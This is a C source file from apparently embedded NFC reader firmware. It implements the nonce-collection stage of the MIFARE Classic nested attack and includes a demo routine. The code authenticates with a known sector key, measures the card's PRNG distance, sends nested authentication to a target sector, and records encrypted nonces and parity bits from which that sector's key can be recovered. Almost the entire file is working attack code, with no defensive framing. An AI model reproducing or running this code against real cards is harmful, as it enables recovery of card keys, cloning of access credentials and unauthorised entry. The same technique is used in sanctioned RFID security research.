#include "X_mf1_toolbox.h"
#include "X_Mifare.h"
#include "X_Crapto1.h"
#include "X_Crypto1.h"

#include "X_mf1_nested.h"

#include "libNFC/X_Core0.h"
#include "libNFC/Comm/X_Comm.h"
#include "libNFC/ISO14A/X_14443A_HW.h"
#include "2-NFC/ISO14A/X_ISO14A_App.h"


extern uint8_t Halt_Func(uint8_t is_encry, struct Crypto1State *pcs);
extern uint64_t bytes_to_num(uint8_t *src, uint32_t len);
extern void num_to_bytes(uint64_t n, size_t len, uint8_t* dest);

#define Attack_Nested_EN
#ifdef Attack_Nested_EN
/*
const uint8_t OddByteParity3[256] = {
  1, 0, 0, 1, 0, 1, 1, 0, 0, 1, 1, 0, 1, 0, 0, 1,
  0, 1, 1, 0, 1, 0, 0, 1, 1, 0, 0, 1, 0, 1, 1, 0,
  0, 1, 1, 0, 1, 0, 0, 1, 1, 0, 0, 1, 0, 1, 1, 0,
  1, 0, 0, 1, 0, 1, 1, 0, 0, 1, 1, 0, 1, 0, 0, 1,
  0, 1, 1, 0, 1, 0, 0, 1, 1, 0, 0, 1, 0, 1, 1, 0,
  1, 0, 0, 1, 0, 1, 1, 0, 0, 1, 1, 0, 1, 0, 0, 1,
  1, 0, 0, 1, 0, 1, 1, 0, 0, 1, 1, 0, 1, 0, 0, 1,
  0, 1, 1, 0, 1, 0, 0, 1, 1, 0, 0, 1, 0, 1, 1, 0,
  0, 1, 1, 0, 1, 0, 0, 1, 1, 0, 0, 1, 0, 1, 1, 0,
  1, 0, 0, 1, 0, 1, 1, 0, 0, 1, 1, 0, 1, 0, 0, 1,
  1, 0, 0, 1, 0, 1, 1, 0, 0, 1, 1, 0, 1, 0, 0, 1,
  0, 1, 1, 0, 1, 0, 0, 1, 1, 0, 0, 1, 0, 1, 1, 0,
  1, 0, 0, 1, 0, 1, 1, 0, 0, 1, 1, 0, 1, 0, 0, 1,
  0, 1, 1, 0, 1, 0, 0, 1, 1, 0, 0, 1, 0, 1, 1, 0,
  0, 1, 1, 0, 1, 0, 0, 1, 1, 0, 0, 1, 0, 1, 1, 0,
  1, 0, 0, 1, 0, 1, 1, 0, 0, 1, 1, 0, 1, 0, 0, 1
};
static inline bool oddparity8(const uint8_t x) {
	return OddByteParity3[x];
}*/

#define NESTED_CORE_PARAM_DEF \
    uint64_t keyKnown,        \
    uint8_t blkKnown,         \
    uint8_t typKnown,         \
    uint8_t targetBlock,      \
    uint8_t targetType        \

uint8_t nested_recover_key(NESTED_CORE_PARAM_DEF, mf1_nested_core_t ncs[SETS_NR]);
//input para:
//keyKnown -- 8
//blkKnown -- 1
//typKnown -- 1
//targetBlock -- 1
//targetType -- 1
//output para:
//uid(4) + targetType(1) + nt0(4) + nr0(4) + nt1(4) + nr1(4)

/**
* @brief    : Nested core, used to collect random numbers. This function is only responsible for collecting, not responsible for conversion and analysis as KS
* @param    :pnc         :Nested core structure, save related communication data
* @param    :keyKnown    : The U64 value of the known secret key of the card
* @param    :blkKnown    :The owner of the known secret key of the card
* @param    :typKnown    : Types of the known secret key of the card, 0x60 (A secret) or 0x61 (B secret)
* @param    :targetBlock : The target sector that requires a Nested attack
* @param    :targetType  :The target key type requires the Nested attack
* @retval   : Successfully return hf_tag_ok, verify the unsuccessful return of the non -hf_tag_ok value
*
*/
static uint8_t nested_recover_core(mf1_nested_core_t *pnc, uint64_t keyKnown, uint8_t blkKnown, uint8_t typKnown, uint8_t targetBlock, uint8_t targetType) 
{
    struct Crypto1State mpcs = {0, 0};
    struct Crypto1State *pcs = &mpcs;
    uint8_t len, status, res;
    uint8_t parity[4] = {0x00};
    uint8_t answer[4] = {0x00};
    static uint32_t uid, nt1, nt2;

    //Convert UID to U32 type, which can be used later
    uid = bytes_to_num(mf1_attack_core.u8Mf1ToolBoxUidArray, 4);
    printf("UID: %08X\n", uid);
    Halt_Func(0, NULL);
    printf("Halt tag at first ...\n");

    //1.WUPA/REQA
    uint16_t resp = X_RF14443A_Reqa();//success return ATQA
    if(resp == 0xFFFF){
        return 1;
    }

    //3.SEL UID -- Quick select
    res = X_RF14443A_SelCL1(mf1_attack_core.u8Mf1ToolBoxUidArray);//success return SAK
    if(res == 0xFF){
        return 3;
    }
    //The first step verification, basic verification does not require nested and encrypted
    res = authex(pcs, uid, blkKnown, typKnown, keyKnown, AUTH_FIRST, &nt1);
    if ( res!= 0) {
        printf("nested_recover_core err4\n");
        return 4;
    }
    // Then there is nested verification
    len = send_cmd(pcs, AUTH_NESTED, targetType, targetBlock, &status, answer, parity, U8ARR_BIT_LEN(answer));
    if ( len != 4) {
        printf("nested_recover_core err5, len= %d\n", len);
        return 5;
    };
        printf("Nested- parity: %02X %02X %02X %02X\n", parity[0], parity[1], parity[2], parity[3]);
    // The first verified explicitly random number
    num_to_bytes(nt1, 4, pnc->nt1);
    // The random number of the password encryption of the nested verification verification
    memcpy(pnc->nt2, answer, 4);
    nt2 = bytes_to_num(answer, 4);
        printf("Nested- nt1 nt2 %u %u\n", nt1, nt2);
        printf("Nested- nt1 nt2 %08X %08X\n", nt1, nt2);
    //Save 3 bit's puppet test seats
    pnc->par = 0;
    pnc->par |= ((oddparity8(answer[0]) != parity[0]) << 0);
    pnc->par |= ((oddparity8(answer[1]) != parity[1]) << 1);
    pnc->par |= ((oddparity8(answer[2]) != parity[2]) << 2);
        printf("Nested- par: %02X\n", pnc->par);

    return 0;
}

/**
* @brief    :NESTED is implemented by default to collect random numbers of the sets_nr group. This function is only responsible for collecting, not responsible for conversion and analysis as KS
* @param    :keyKnown    : The U64 value of the known secret key of the card
* @param    :blkKnown    :The owner of the known secret key of the card
* @param    :typKnown    : Types of the known secret key of the card, 0x60 (A secret) or 0x61 (B secret)
* @param    :targetBlock : The target sector that requires a Nested attack
* @param    :targetType  : The target key type requires the Nested attack
* @param    :ncs         : Nested core structure array, save related communication data
* @retval   :The attack success return STATUS_HF_TAG_OK, else return the error code
*
*/
uint8_t nested_recover_key(uint64_t keyKnown, uint8_t blkKnown, uint8_t typKnown, uint8_t targetBlock, uint8_t targetType, mf1_nested_core_t ncs[SETS_NR]) 
{
    uint8_t m, res;
    uint32_t dist;

    res = X_RF14443A_GetUid(mf1_attack_core.u8Mf1ToolBoxUidArray);
    if (res != 0) {
        return res;
    }
    if (mf1_attack_core.u8Mf1ToolBoxUidArray[0] == 0x88)  //7B
    {
        return 0xFF;
    }

    //distance
    res = measure_distance(keyKnown, blkKnown, typKnown, &dist);
    if (res != 0){
        return res;
    }
    mf1_attack_core.distance = dist;
    printf("distance: %d\n", dist);

    //Then collect the specified number of random array
    for (m = 0; m < SETS_NR; m++) {
        res = nested_recover_core(
                  &(ncs[m]),
                  keyKnown,
                  blkKnown,
                  typKnown,
                  targetBlock,
                  targetType
              );
        if (res != 0) {
            return res;
        }
    }
    return 0;
}

#if 1

//mf1_nested_core_t nested_core;
mf1_nested_core_t test_ncs[SETS_NR];

uint8_t X_nested_demo()
{
    printf("X_nested_demo\n");

    mf1_prng_type_t nested_prng_type;
    uint32_t dist;
    uint8_t res;

    uint64_t SNkeyKnown;
    uint32_t SNuid;
    uint8_t SNblkKnown, SNtypKnown, SNtargetBlock, SNtargetType;
    
	SNkeyKnown = mf1_attack_core.keyKnown;
    SNblkKnown = mf1_attack_core.blkKnown;
    SNtypKnown = mf1_attack_core.typKnown;
    SNtargetBlock = mf1_attack_core.targetBlock;
    SNtargetType = mf1_attack_core.targetType;

    //采集数据 -- 包含距离测量(仅打印出来供参考，实际没有什么用途)
    RF14443A_Carrier_On_Delay(1000); //2.36ms   //32/fc
    X_PIOCapture1Init();

    if (0 == nested_recover_key(SNkeyKnown, SNblkKnown, SNtypKnown, SNtargetBlock, SNtargetType, test_ncs))
    {
        printf("nested ok..\n");

        printf("nested uid: %02X %02X %02X %02X\n", 
            mf1_attack_core.u8Mf1ToolBoxUidArray[0], mf1_attack_core.u8Mf1ToolBoxUidArray[1], mf1_attack_core.u8Mf1ToolBoxUidArray[2], mf1_attack_core.u8Mf1ToolBoxUidArray[3] );

        printf("nested nt0: %02X %02X %02X %02X\n", 
            test_ncs[0].nt1[0], test_ncs[0].nt1[1], test_ncs[0].nt1[2], test_ncs[0].nt1[3] );
        printf("nested nr0: %02X %02X %02X %02X\n", 
            test_ncs[0].nt2[0], test_ncs[0].nt2[1], test_ncs[0].nt2[2], test_ncs[0].nt2[3] );
        printf("nested par0: %02X\n", test_ncs[0].par);

        printf("nested nt1: %02X %02X %02X %02X\n", 
            test_ncs[1].nt1[0], test_ncs[1].nt1[1], test_ncs[1].nt1[2], test_ncs[1].nt1[3] );
        printf("nested nr1: %02X %02X %02X %02X\n", 
            test_ncs[1].nt2[0], test_ncs[1].nt2[1], test_ncs[1].nt2[2], test_ncs[1].nt2[3] );
        printf("nested par1: %02X\n", test_ncs[1].par);
    
        res = 0x20;
    }
    else res = 0x21;

    X_PIOCapture1Deinit();
    X_NFCFiledOff();

    return res;
}
#endif

#endif